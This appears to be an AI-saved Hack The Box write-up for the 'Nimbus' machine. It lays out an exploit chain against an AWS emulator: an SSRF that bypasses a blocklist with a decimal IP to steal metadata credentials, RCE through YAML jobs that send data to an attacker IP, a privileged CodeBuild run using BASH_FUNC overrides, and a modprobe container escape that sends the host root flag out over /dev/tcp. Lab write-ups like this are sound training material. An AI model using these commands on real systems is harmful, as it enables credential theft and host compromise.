# Wrote Nimbus-Writeup.md
# Hack The Box - Nimbus (Hard, Linux / AWS Emulator)

Target: `10.129.245.218`
Web: `http://nimbus.htb` (v1.4.2)
Services: SSH `22`, HTTP `80`, port `3000` filtered externally

## Flags

| Flag | Path | Value |
|------|------|-------|
| User | `/home/worker/user.txt` (data-wrangler container) | `a40dc6a947df8efe35456c2e8a1c10cb` |
| Root | `/root/root.txt` (host) | `46ec03a593ed01cfb0bc32d753ea6279` |

## Attack Chain

```
HTTP /jobs/preview SSRF -> IMDS credentials (nimbus-web-role)
  -> aws.nimbus.htb STS/SQS -> send job to nimbus-jobs
  -> worker yaml.load + python3 -c -> RCE as datawrangler (uid 988)
  -> internal floci:4566 (test/test = IAM root)
  -> privileged CodeBuild (floci/floci:latest)
  -> BASH_FUNC_id%% / BASH_FUNC_gosu%% entrypoint bypass
  -> container runs as real root with full caps
  -> /proc/sys/kernel/modprobe usermode-helper escape
  -> host /root/root.txt
```

## 1. Recon

```bash
nmap -sC -sV -p- --min-rate 3000 -T4 10.129.245.218
```

Only `22/tcp` (SSH) and `80/tcp` (nginx) were open. Port `3000` was filtered
from outside.

```bash
echo '10.129.245.218 nimbus.htb' >> /etc/hosts
curl -s http://nimbus.htb/api/v1/health
```

```json
{"services":{"queue":{"endpoint":"http://aws.nimbus.htb","status":"ok"},
"scheduler":{"endpoint":"http://aws.nimbus.htb","status":"ok"},
"storage":{"endpoint":"http://aws.nimbus.htb","status":"ok"}},
"status":"healthy","version":"1.4.2"}
```

The app exposes `/jobs` and a `POST /jobs/preview` endpoint that accepts a
`url` and fetches it. `aws.nimbus.htb` is a vhost on the target:

```bash
echo '10.129.245.218 aws.nimbus.htb' >> /etc/hosts
curl -s http://aws.nimbus.htb/
# AWS STS InvalidClientTokenId error
```

## 2. SSRF to IMDS

`/jobs/preview` is a full-read SSRF. The blocklist blocks `169.254.169.254`,
`127.0.0.1`, `localhost`, `aws.nimbus.htb`, hex IPs and nip.io, but not the
decimal form of the link-local address:

```bash
# 2852039166 = 169.254.169.254
curl -s -X POST http://nimbus.htb/jobs/preview \
  --data-urlencode 'url=http://2852039166/latest/meta-data/iam/security-credentials/nimbus-web-role?x=.yaml'
```

The `?x=.yaml` suffix satisfies the `.yaml` check. The response contains the
role credentials:

```
AccessKeyId:     ASIAQX4PG7L2K9M3N5R8
SecretAccessKey: bXJ7K8mP/q2Hf+vN9wT4LcRe5Y1Aoz3DhU6gKjQs
Token:           IQoJb3JpZ2luX2VjEHQa...
```

## 3. AWS Emulator Enumeration

Save the IMDS JSON and use boto3 with `endpoint_url=http://aws.nimbus.htb`:

```python
import json, boto3
d = json.load(open('imds.json'))
s = boto3.Session(aws_access_key_id=d['AccessKeyId'],
                  aws_secret_access_key=d['SecretAccessKey'],
                  aws_session_token=d['Token'], region_name='us-east-1')
sts = s.client('sts', endpoint_url='http://aws.nimbus.htb')
print(sts.get_caller_identity())
sqs = s.client('sqs', endpoint_url='http://aws.nimbus.htb')
print(sqs.list_queues())
```

```
Arn: arn:aws:sts::847219365028:assumed-role/nimbus-web-role/i-0a1b2c3d4e5f6789a
QueueUrls: ['http://floci:4566/847219365028/nimbus-jobs']
```

The returned queue URL uses the internal hostname `floci`. Send messages using
the external proxy URL instead:

```python
sqs.send_message(
    QueueUrl='http://aws.nimbus.htb/847219365028/nimbus-jobs',
    MessageBody=yaml_job
)
```

## 4. Worker RCE via SQS

The S3 bucket `nimbus-dev-artifacts` contains `source/worker.py`. It shows:

```python
job = yaml.load(body, Loader=yaml.Loader)
script = job.get("script", "")
subprocess.run(["python3", "-c", script], capture_output=True, text=True, timeout=30)
```

A YAML job with a `script` field therefore gives code execution in the
`data-wrangler` container. The worker has a 30 second timeout, so callbacks are
used for output.

```yaml
name: recon
schedule: "on-demand"
runtime: python3.11
script: |
  import os, socket, json, urllib.request
  out = {"id": os.popen("id").read(), "host": socket.gethostname(),
         "home": os.listdir(os.path.expanduser("~")),
         "userflag": os.popen("cat ~/user.txt 2>/dev/null").read()}
  urllib.request.urlopen("http://10.10.14.55:9000/worker_recon",
                         data=json.dumps(out).encode(), timeout=10)
```

Result: `uid=988(datawrangler)`, host `data-wrangler`, and the user flag:

```
a40dc6a947df8efe35456c2e8a1c10cb
```

## 5. Internal floci Admin

From the worker, the emulator is reachable directly at `floci:4566` with
`test/test`:

```python
kw = dict(endpoint_url="http://floci:4566",
          aws_access_key_id="test", aws_secret_access_key="test",
          region_name="us-east-1")
boto3.client("sts", **kw).get_caller_identity()
# arn:aws:iam::847219365028:root
```

This gives full IAM access to services including S3, SQS, SSM, Secrets Manager,
Lambda, ECS, EC2, CodeBuild and EKS.

## 6. Privileged CodeBuild

floci honors `privilegedMode: true`, which creates a real `--privileged`
container. The only populated image is `floci/floci:latest`.

Two obstacles:

1. The entrypoint drops privileges with `gosu` if it believes it is root.
2. The image lacks Python, so the escape must be shell-based.

Bypass with exported bash functions:

- `BASH_FUNC_id%%` returns a fake uid (`uid=0(root)`), so the entrypoint's
  check skips the drop.
- `BASH_FUNC_gosu%%` overrides `gosu` with the escape payload if it is called.

Project JSON (simplified):

```json
{
  "source": {"type": "NO_SOURCE", "buildspec": "..."},
  "artifacts": {"type": "NO_ARTIFACTS"},
  "environment": {
    "type": "LINUX_CONTAINER",
    "image": "floci/floci:latest",
    "computeType": "BUILD_GENERAL1_SMALL",
    "privilegedMode": true,
    "environmentVariables": [
      {"name": "BASH_FUNC_gosu%%", "value": "() { ...escape... }", "type": "PLAINTEXT"},
      {"name": "BASH_FUNC_id%%", "value": "() { echo \"uid=0(root) gid=0(root) groups=0(root)\"; }", "type": "PLAINTEXT"}
    ]
  },
  "serviceRole": "arn:aws:iam::847219365028:role/service-role/codebuild"
}
```

The buildspec must start with `mkdir -p /codebuild/output` and keep the number
of commands small. The second command contains a heredoc fallback that performs
the same escape if the entrypoint bypass works.

Observed build result:

```
BID=uid=0(root) gid=0(root) groups=0(root)
BCAP=CapEff: 000001ffffffffff
BUPPER=/var/lib/containerd/io.containerd.snapshotter.v1.overlayfs/snapshots/168/fs
```

## 7. modprobe Host Escape

The privileged container can write `/proc/sys/kernel/modprobe`. The overlay
upperdir is a host path that maps to the container root.

```sh
U=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /proc/self/mounts | head -1)

printf '#!/bin/sh\ncat /root/root.txt > %s/rf 2>&1\nchmod 644 %s/rf\n' "$U" "$U" > /pwn.sh
chmod +x /pwn.sh

echo "$U/pwn.sh" > /proc/sys/kernel/modprobe

printf '\xff\xff\xff\xff' > /x
chmod +x /x
/x 2>/dev/null
sleep 2
cat /rf > /dev/tcp/10.10.14.55/9002
```

Executing the invalid ELF triggers `request_module`, which causes the host
kernel to run the configured usermode helper as host root. The helper copies
`/root/root.txt` into the overlay upperdir, visible inside the container at
`/rf`. Exfiltrated result:

```
46ec03a593ed01cfb0bc32d753ea6279
```

## Troubleshooting Notes

- SSRF blocklist matches literal strings; decimal IP notation bypasses it.
- SQS queue URLs returned by the emulator use `floci:4566`; rewrite the host to
  `aws.nimbus.htb` when sending from outside.
- Worker scripts are limited to 30 seconds; launch CodeBuild and return rather
  than waiting inside the job.
- CodeBuild buildspec command count matters on floci; keep it to two commands
  and create `/codebuild/output` first.
- The privileged container has `CapEff=0x1ffffffffff`; `/proc/sys` is writable.
- `modprobe_path` is more reliable than `core_pattern` in this environment.
